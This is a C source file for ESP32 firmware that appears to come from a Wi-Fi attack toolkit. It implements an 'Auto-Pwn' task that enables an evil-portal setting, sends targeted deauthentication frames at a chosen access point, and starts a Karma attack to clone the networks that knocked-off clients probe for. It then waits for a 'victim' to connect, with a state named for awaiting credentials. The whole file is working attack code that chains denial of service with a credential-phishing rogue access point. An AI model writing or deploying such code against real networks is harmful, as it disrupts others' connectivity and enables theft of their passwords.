#include "auto_pwn.h"
#include "esp_log.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "karma_attack.h"
#include "settings_mgr.h"
#include "wifi_deauth.h"
#include "wifi_manager.h"
#include <string.h>

static const char *TAG = "auto_pwn";

static volatile autopwn_state_t s_state = AUTOPWN_STATE_IDLE;
static TaskHandle_t s_task_handle = NULL;
static volatile bool s_abort = false;

static uint8_t s_target_bssid[6];
static uint8_t s_target_channel;

static void auto_pwn_task(void *pvParameters) {
  ESP_LOGI(
      TAG,
      "Starting Auto-Pwn Chain on BSSID: %02X:%02X:%02X:%02X:%02X:%02X Ch: %d",
      s_target_bssid[0], s_target_bssid[1], s_target_bssid[2],
      s_target_bssid[3], s_target_bssid[4], s_target_bssid[5],
      s_target_channel);

  s_state = AUTOPWN_STATE_ATTACKING;
  s_abort = false;

  /* 1. Ensure Evil Portal is enabled (runtime + NVS) */
  app_settings_t tmp_settings;
  memcpy(&tmp_settings, settings_get(), sizeof(app_settings_t));
  if (!tmp_settings.evil_portal_enabled) {
    tmp_settings.evil_portal_enabled = true;
    settings_save(&tmp_settings);
  }

  /* Snapshot clients already on our admin AP so operator phone is ignored */
  int baseline_clients = wifi_manager_get_sta_count();

  /* 2. Start Targeted Deauth */
  ESP_LOGI(TAG, "Triggering Targeted Deauthentication...");
  wifi_deauth_start(s_target_bssid, NULL, s_target_channel);

  /* Wait a few seconds for clients to disconnect and start probing */
  for (int i = 0; i < 30 && !s_abort; i++) {
    vTaskDelay(pdMS_TO_TICKS(100));
  }

  if (s_abort) {
    goto cleanup;
  }

  /* 3. Start Karma Attack to catch the probes and clone the network */
  ESP_LOGI(TAG, "Triggering Karma Attack to clone probed networks...");
  karma_attack_start();

  /* 4. Wait for a NEW client (not the operator already connected) */
  ESP_LOGI(TAG, "Waiting for victim to connect...");
  s_state = AUTOPWN_STATE_WAIT_CREDENTIALS;

  int loop_counter = 0;
  while (s_state == AUTOPWN_STATE_WAIT_CREDENTIALS && !s_abort) {
    int current = wifi_manager_get_sta_count();
    if (current > baseline_clients) {
      ESP_LOGW(TAG, "Victim Associated! Stopping Deauth & Karma.");
      wifi_deauth_stop();
      karma_attack_stop();
      s_state = AUTOPWN_STATE_DONE;
      break;
    }

    vTaskDelay(pdMS_TO_TICKS(1000));
    loop_counter++;
    if (loop_counter > 60) {
      ESP_LOGE(TAG, "Auto-Pwn timed out waiting for victim.");
      s_state = AUTOPWN_STATE_IDLE;
      break;
    }
  }

cleanup:
  wifi_deauth_stop();
  karma_attack_stop();
  if (s_abort) {
    s_state = AUTOPWN_STATE_IDLE;
  }
  s_task_handle = NULL;
  vTaskDelete(NULL);
}

esp_err_t auto_pwn_start(const uint8_t *bssid, uint8_t channel) {
  if (s_state != AUTOPWN_STATE_IDLE && s_state != AUTOPWN_STATE_DONE) {
    return ESP_ERR_INVALID_STATE;
  }

  if (bssid == NULL) {
    return ESP_ERR_INVALID_ARG;
  }

  memcpy(s_target_bssid, bssid, 6);
  s_target_channel = channel;
  s_abort = false;

  if (xTaskCreate(auto_pwn_task, "auto_pwn", 4096, NULL, 5, &s_task_handle) !=
      pdPASS) {
    return ESP_FAIL;
  }

  return ESP_OK;
}

esp_err_t auto_pwn_stop(void) {
  if (s_state == AUTOPWN_STATE_IDLE || s_state == AUTOPWN_STATE_DONE) {
    return ESP_OK;
  }

  /* Cooperative abort — do not vTaskDelete a running task (unsafe) */
  s_abort = true;
  wifi_deauth_stop();
  karma_attack_stop();

  for (int i = 0; i < 50 && s_task_handle != NULL; i++) {
    vTaskDelay(pdMS_TO_TICKS(100));
  }

  s_state = AUTOPWN_STATE_IDLE;
  ESP_LOGI(TAG, "Auto-Pwn aborted.");
  return ESP_OK;
}

autopwn_state_t auto_pwn_get_state(void) { return s_state; }
